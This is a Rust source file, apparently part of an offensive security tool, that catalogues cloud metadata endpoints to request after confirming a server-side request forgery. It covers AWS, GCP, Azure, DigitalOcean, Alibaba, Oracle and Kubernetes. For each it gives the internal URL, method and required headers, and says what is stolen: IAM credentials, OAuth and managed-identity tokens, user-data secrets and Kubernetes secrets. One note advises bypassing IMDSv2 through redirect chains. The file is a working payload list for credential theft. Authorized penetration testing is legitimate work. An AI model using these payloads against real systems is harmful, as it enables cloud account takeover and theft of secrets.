//! Metadata endpoints worth requesting once an SSRF is confirmed.

use serde_json::{Map, Value, json};

struct Endpoint {
    provider: &'static str,
    url: &'static str,
    method: &'static str,
    headers: &'static [(&'static str, &'static str)],
    yields: &'static str,
    notes: &'static str,
}

impl Endpoint {
    fn to_json(&self) -> Value {
        let headers: Map<_, _> = self
            .headers
            .iter()
            .map(|(name, value)| ((*name).into(), json!(value)))
            .collect();
        json!({
            "provider": self.provider,
            "url": self.url,
            "method": self.method,
            "headers": headers,
            "yields": self.yields,
            "notes": self.notes,
        })
    }
}

/// The catalogue for one provider, or all of it for an empty name.
pub(crate) fn endpoints(provider: &str) -> Value {
    let found: Vec<_> = CATALOGUE
        .iter()
        .filter(|endpoint| provider.is_empty() || endpoint.provider == provider)
        .map(Endpoint::to_json)
        .collect();
    json!({"count": found.len(), "endpoints": found})
}

const CATALOGUE: &[Endpoint] = &[
    Endpoint {
        provider: "aws",
        url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        method: "GET",
        headers: &[],
        yields: "IAM role name (v1)",
        notes: "IMDSv1 — often blocked. Redirect chains sometimes bypass IMDSv2.",
    },
    Endpoint {
        provider: "aws",
        url: "http://169.254.169.254/latest/api/token",
        method: "PUT",
        headers: &[("X-aws-ec2-metadata-token-ttl-seconds", "21600")],
        yields: "IMDSv2 session token",
        notes: "",
    },
    Endpoint {
        provider: "aws",
        url: "http://169.254.169.254/latest/user-data",
        method: "GET",
        headers: &[],
        yields: "EC2 user-data (often contains boot secrets)",
        notes: "",
    },
    Endpoint {
        provider: "gcp",
        url: "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        method: "GET",
        headers: &[("Metadata-Flavor", "Google")],
        yields: "Service account OAuth2 token",
        notes: "",
    },
    Endpoint {
        provider: "gcp",
        url: "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true",
        method: "GET",
        headers: &[("Metadata-Flavor", "Google")],
        yields: "Instance attributes (startup scripts, env)",
        notes: "",
    },
    Endpoint {
        provider: "azure",
        url: "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
        method: "GET",
        headers: &[("Metadata", "true")],
        yields: "Managed identity token (ARM)",
        notes: "",
    },
    Endpoint {
        provider: "azure",
        url: "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        method: "GET",
        headers: &[("Metadata", "true")],
        yields: "Instance compute metadata",
        notes: "",
    },
    Endpoint {
        provider: "digitalocean",
        url: "http://169.254.169.254/metadata/v1/",
        method: "GET",
        headers: &[],
        yields: "Droplet metadata root",
        notes: "",
    },
    Endpoint {
        provider: "alibaba",
        url: "http://100.100.100.200/latest/meta-data/",
        method: "GET",
        headers: &[],
        yields: "Alibaba ECS metadata",
        notes: "",
    },
    Endpoint {
        provider: "oracle",
        url: "http://169.254.169.254/opc/v1/instance/",
        method: "GET",
        headers: &[("Authorization", "Bearer Oracle")],
        yields: "OCI instance metadata",
        notes: "",
    },
    Endpoint {
        provider: "kubernetes",
        url: "https://kubernetes.default.svc/api/v1/namespaces/default/secrets",
        method: "GET",
        headers: &[],
        yields: "Namespace secret list (if SA token is mounted)",
        notes: "",
    },
];
